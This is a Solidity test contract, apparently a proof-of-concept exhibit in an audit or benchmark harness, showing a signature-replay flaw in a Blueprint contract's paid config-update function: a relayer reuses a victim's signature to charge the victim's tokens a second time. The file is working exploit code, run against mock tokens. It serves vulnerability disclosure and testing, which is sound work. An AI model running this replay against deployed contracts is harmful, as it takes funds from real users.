// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_420_L09_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    uint256 private constant COST = 100e18;

    string private constant BASE64_PROPOSAL = "proposal";
    string private constant SERVER_URL = "https://server";
    string private constant UPDATED_CONFIG = "updatedConfig";
    string private constant SIGNING_DOMAIN = "app.crestal.network";

    address private victim;
    address private relayer;
    bytes32 private requestID;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        relayer = address(0xB0B);

        _victim(victim);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();

        bytes memory sig = _signUpdate();

        // Victim performs the first legitimate update with their signature.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, UPDATED_CONFIG, sig
        );

        uint256 balBefore = mockToken.balanceOf(victim);

        // Relayer replays the same victim signature; victim is charged again.
        vm.prank(relayer);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, UPDATED_CONFIG, sig
        );

        uint256 balAfter = mockToken.balanceOf(victim);
        assertEq(balBefore - balAfter, COST, "victim was not charged by relayer replay");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(victim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId, BASE64_PROPOSAL, workerAddress, SERVER_URL, address(mockToken)
        );
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, UPDATED_CONFIG, SIGNING_DOMAIN
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
